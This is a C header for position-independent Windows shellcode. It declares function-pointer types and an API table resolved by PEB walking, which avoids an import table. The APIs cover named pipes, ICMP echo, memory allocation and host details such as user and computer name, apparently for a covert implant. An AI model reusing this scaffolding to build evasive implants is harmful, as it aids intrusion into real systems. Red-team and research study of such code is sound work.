#ifndef SHELLCODE_WIN_API_H
#define SHELLCODE_WIN_API_H

/*
 * Dynamic Windows API resolution for position-independent shellcode.
 * Resolves all required APIs via PEB walking (no import table needed).
 *
 * Usage: call sc_resolve_apis() once at shellcode entry.
 * All APIs are then available via the global `api` struct.
 */

#include <stdint.h>
#include <stddef.h>

/* ── Minimal Windows type definitions ────────────────────────── */

typedef void *HANDLE;
typedef void *HMODULE;
typedef unsigned long DWORD;
typedef int BOOL;
typedef unsigned char BYTE;
typedef char *LPSTR;
typedef const char *LPCSTR;
typedef void *LPVOID;
typedef const void *LPCVOID;
typedef unsigned long *LPDWORD;
typedef struct _OVERLAPPED *LPOVERLAPPED;
typedef struct _SECURITY_ATTRIBUTES *LPSECURITY_ATTRIBUTES;

#define INVALID_HANDLE_VALUE ((HANDLE)(intptr_t)-1)
#define TRUE  1
#define FALSE 0

/* Named pipe / file constants */
#define GENERIC_READ      0x80000000
#define GENERIC_WRITE     0x40000000
#define OPEN_EXISTING     3
#define FILE_ATTRIBUTE_NORMAL 0x80

/* Memory allocation */
#define MEM_COMMIT   0x1000
#define MEM_RESERVE  0x2000
#define MEM_RELEASE  0x8000
#define PAGE_READWRITE 0x04

/* ICMP */
#define IP_SUCCESS           0
#define IP_STATUS_BASE      11000

/* ── Function pointer typedefs ───────────────────────────────── */

/* kernel32 */
typedef HMODULE  (__stdcall *fn_LoadLibraryA)(LPCSTR);
typedef void*    (__stdcall *fn_GetProcAddress)(HMODULE, LPCSTR);
typedef HANDLE   (__stdcall *fn_CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef BOOL     (__stdcall *fn_ReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL     (__stdcall *fn_WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL     (__stdcall *fn_CloseHandle)(HANDLE);
typedef void     (__stdcall *fn_Sleep)(DWORD);
typedef LPVOID   (__stdcall *fn_VirtualAlloc)(LPVOID, size_t, DWORD, DWORD);
typedef BOOL     (__stdcall *fn_VirtualFree)(LPVOID, size_t, DWORD);
typedef DWORD    (__stdcall *fn_GetLastError)(void);
typedef void     (__stdcall *fn_ExitThread)(DWORD);
typedef BOOL     (__stdcall *fn_WaitNamedPipeA)(LPCSTR, DWORD);
typedef BOOL     (__stdcall *fn_PeekNamedPipe)(HANDLE, LPVOID, DWORD, LPDWORD, LPDWORD, LPDWORD);
typedef BOOL     (__stdcall *fn_GetComputerNameA)(LPSTR, LPDWORD);
typedef DWORD    (__stdcall *fn_GetCurrentProcessId)(void);
typedef BOOL     (__stdcall *fn_GetUserNameA)(LPSTR, LPDWORD);
typedef DWORD    (__stdcall *fn_GetModuleFileNameA)(HMODULE, LPSTR, DWORD);
typedef DWORD    (__stdcall *fn_GetTickCount)(void);

/* iphlpapi / icmp */
typedef HANDLE   (__stdcall *fn_IcmpCreateFile)(void);
typedef BOOL     (__stdcall *fn_IcmpCloseHandle)(HANDLE);
typedef DWORD    (__stdcall *fn_IcmpSendEcho)(HANDLE, uint32_t, LPVOID, uint16_t,
                                              void*, LPVOID, DWORD, DWORD);

/* ws2_32 */
typedef int      (__stdcall *fn_WSAStartup)(uint16_t, void*);
typedef uint32_t (__stdcall *fn_inet_addr)(const char*);

/* bcrypt (for random bytes) */
typedef long     (__stdcall *fn_BCryptGenRandom)(void*, BYTE*, DWORD, DWORD);

#define BCRYPT_USE_SYSTEM_PREFERRED_RNG 0x00000002

/* ── Resolved API table ──────────────────────────────────────── */

typedef struct {
    /* kernel32 */
    fn_LoadLibraryA      LoadLibraryA;
    fn_GetProcAddress    GetProcAddress;
    fn_CreateFileA       CreateFileA;
    fn_ReadFile          ReadFile;
    fn_WriteFile         WriteFile;
    fn_CloseHandle       CloseHandle;
    fn_Sleep             Sleep;
    fn_VirtualAlloc      VirtualAlloc;
    fn_VirtualFree       VirtualFree;
    fn_GetLastError      GetLastError;
    fn_ExitThread        ExitThread;
    fn_WaitNamedPipeA    WaitNamedPipeA;
    fn_PeekNamedPipe     PeekNamedPipe;
    fn_GetComputerNameA  GetComputerNameA;
    fn_GetCurrentProcessId GetCurrentProcessId;
    fn_GetUserNameA      GetUserNameA;
    fn_GetModuleFileNameA GetModuleFileNameA;
    fn_GetTickCount      GetTickCount;

    /* iphlpapi */
    fn_IcmpCreateFile    IcmpCreateFile;
    fn_IcmpCloseHandle   IcmpCloseHandle;
    fn_IcmpSendEcho      IcmpSendEcho;

    /* ws2_32 */
    fn_WSAStartup        WSAStartup;
    fn_inet_addr         inet_addr;

    /* bcrypt */
    fn_BCryptGenRandom   BCryptGenRandom;
} win_api_t;

extern win_api_t api;

/* Resolve all APIs. Returns 0 on success, -1 on failure. */
int sc_resolve_apis(void);

#endif /* SHELLCODE_WIN_API_H */
